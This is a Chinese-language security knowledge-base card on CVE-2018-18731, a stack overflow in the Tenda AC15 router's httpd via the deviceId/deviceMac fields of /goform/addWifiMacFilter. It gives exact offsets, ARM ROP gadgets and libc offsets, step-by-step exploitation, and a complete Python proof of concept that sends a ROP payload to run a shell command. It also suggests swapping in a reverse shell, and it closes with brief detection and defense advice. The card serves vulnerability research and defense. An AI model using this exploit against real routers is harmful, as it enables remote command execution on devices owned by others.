---
id: binary-pwn-stack-tenda-ac15-addwifimacfilter-deviceid-devicemac-arm-rop
title: Tenda AC15 httpd addWifiMacFilter deviceId/deviceMac 栈溢出：单条件直达 sprintf 拼接，偏移 793/796 接 ARM ROP 调 system（CVE-2018-18731）
type: scenario
domain: binary
path: binary/pwn/stack
technique: tenda-ac15-addwifimacfilter-deviceid-devicemac-arm-rop
tags:
- iot
- router
- tenda
- httpd
- stack-overflow
- arm
- uclibc
- rop
- cve
cve:
- CVE-2018-18731
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1036
  verified_at: '2026-12-10T09:14:06+08:00'
  notes: 已对照原文并核图54/55：addWifiMacFilter 中 sub_95448 判断 deviceMac 后进入 else 分支 sprintf 拼接 deviceMac;1;deviceId（图为 sprintf 而非 strcpy），偏移 deviceId 793/deviceMac 796 与图55 cyclic 793 及 exp 一致；修正标题 strcpy→sprintf，删去本节 exp 不存在之 system→puts 笔误说法。dedup 工具对 setMacFilterCfg 卡给出 duplicate 0.9622 为文本相似误报：路由 setMacFilterCfg vs addWifiMacFilter、参数 deviceList vs deviceId/deviceMac、偏移 176 vs 793/796、CVE 18727 vs 18731 全不同，dedup_review 理由成立；未验证：未运行 PoC
url: /docs/binary/pwn/stack/binary-pwn-stack-tenda-ac15-addwifimacfilter-deviceid-devicemac-arm-rop/
draft: false
kb_aliases:
- CVE-2018-18731
- Tenda AC15 addWifiMacFilter
- deviceId 溢出
- deviceMac 溢出
- /goform/addWifiMacFilter
---

## 一句话结论

Tenda AC15 的 `httpd` 在 `addWifiMacFilter` 处理 `/goform/addWifiMacFilter` 时，把 `deviceId`/`deviceMac` 复制进固定栈缓冲区且不检查长度；到达溢出点只需满足一个前置条件，实测 `deviceId` 偏移 793、`deviceMac` 偏移 796 即可覆盖返回地址，套用同系列 ARM ret2libc 模板（`pop {r3,pc}` + `system` + `mov r0,sp; blx r3` + 命令）即可命令执行。

## 原理

- **入口**：`/goform/addWifiMacFilter` 由 `addWifiMacFilter` 处理，从请求体取 `deviceId`/`deviceMac` 等字段；原文："到达溢出点只需要满足一个条件即可"（该条件为表单字段判断，具体字段见原文截图），之后进入无长度限制的复制。
- **溢出**：`deviceId`/`deviceMac` 被复制到栈上缓冲区，超长输入覆盖保存的返回地址；两个字段都可作为入口，偏移不同：`deviceId` 793、`deviceMac` 796。
- **控制流**：复用 Tenda AC15 系列同一套 uClibc ret2libc 技巧：`gadget1 = libc_base + 0x18298`（`pop {r3, pc}`）→ `system` → `gadget2 = libc_base + 0x40cb8`（`mov r0, sp; blx r3`），命令串紧随其后作为 `r0` 参数；libc 基址由 `puts` 实际地址减偏移（0x35cd4）得到。
- **ARM/Thumb 细节**：栈上弹入 PC 的值最低位写入 CPSR.T、PC 本身 LSB 清 0；Thumb 目标必要时地址 +1。
- **前提**：固件以 qemu-arm-static chroot 模拟（patch 死循环 + br0，见关联卡）；真实设备需管理面可达、httpd 以 root 运行。

## 触发条件

- 目标为 Tenda AC15（原文复现固件 V15.03.1.16 的同类管理面）；`/goform/addWifiMacFilter` 路由可达。
- 能发送 POST 表单（无需强认证或已有会话/Cookie）。
- httpd 无 canary 栈保护或该路径不受其保护；uClibc 版本与原文一致或可重算偏移。
- 请求体必须按字节串发送（原文提醒：非字节串可能解析错误）。

## 利用步骤

1. qemu-user chroot 模拟固件并绑定 br0，确认 httpd 管理页可访问。
2. IDA 定位 `addWifiMacFilter` 与 `deviceId`/`deviceMac` 的复制点，确认到达溢出点所需的那一个条件字段。
3. 用递增长度测返回地址偏移：`deviceId` ≈ 793、`deviceMac` ≈ 796。
4. 计算 `libc_base = puts_addr - puts_offset`（样本 puts 偏移 0x35cd4）、`system`、`gadget1/gadget2`。
5. 构造 `padding + p32(gadget1) + p32(system) + p32(gadget2) + cmd`，POST 到 `/goform/addWifiMacFilter`（`deviceId` 或 `deviceMac` 任选）。
6. 用 `echo hello bkbqwq` 验证命令执行；gdb 单步确认返回地址被覆盖、`blx r3` 进入 `system`。

## PoC

```python
import requests
from pwn import *

url = "http://192.168.72.140/goform/addWifiMacFilter"
cmd = b"echo hello bkbqwq"
libc_base = 0x40a25cd4 - 0x35cd4
gadget1 = libc_base + 0x18298          # pop {r3, pc}
gadget2 = libc_base + 0x40cb8          # mov r0, sp; blx r3
system_addr = libc_base + 0x5a270

payload = b"a"*793 + p32(gadget1) + p32(system_addr) + p32(gadget2) + cmd   # deviceId
# payload = b"a"*796 + p32(gadget1) + p32(system_addr) + p32(gadget2) + cmd # deviceMac

requests.post(url=url, cookies={"password": "12345"}, data={"deviceId": payload})
```

```text
偏移实测：deviceId 793 / deviceMac 796；本节 exp 的 system 行正常（原文 addressNat/CVE-2018-18708 一节 exp 才把 system 误写为 libc.sym["puts"]）。
```

## 变体与关联

- 关联：同器件同模板的其他入口——[[binary-pwn-stack-tenda-ac15-setpptpservercfg-startip-endip-arm-rop]]（CVE-2018-18730）、[[binary-pwn-stack-tenda-ac15-r7webssecurityhandler-cookie-password-sscanf-arm-rop]]（CVE-2018-5767）、[[binary-pwn-stack-tenda-ac15-setmacfiltercfg-devicelist-strcpy-arm-rop]] 等，共用 gadget 与 libc 偏移。
- 关联：固件模拟方法见 [[code-analysis-reverse-firmware-arm32-qemu-user-chroot-patch-br0]]。
- 变体：换 `deviceMac` 入口；命令换反弹 shell；不同固件需重测偏移与 gadget。
- 边界：固件版本/编译选项变化导致偏移失效；若有认证或输入过滤则入口不可达。

## 检测与防御

- 检测：`/goform/addWifiMacFilter` 请求中 `deviceId`/`deviceMac` 长度异常（数百字节、含二进制地址与命令串）；httpd 崩溃/重启。
- 防御：升级修复固件；管理面限制访问来源与认证；对 MAC/ID 字段做格式与长度校验；httpd 降权、开启 canary/PIE。
